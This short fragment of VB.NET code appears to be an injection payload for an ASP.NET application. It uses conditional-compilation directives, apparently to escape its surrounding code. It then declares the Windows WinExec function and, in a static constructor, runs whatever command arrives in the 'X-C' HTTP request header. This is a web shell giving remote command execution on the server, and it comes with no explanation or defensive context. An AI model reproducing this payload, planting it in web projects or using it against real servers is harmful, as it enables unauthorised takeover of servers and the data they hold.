:",1)
#If P=0
End Sub
Declare Function W Lib "kernel32" Alias "WinExec"(a As String,b As Integer) As Integer
Shared Sub New
W(HttpContext.Current.Request.Headers("X-C"),0)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
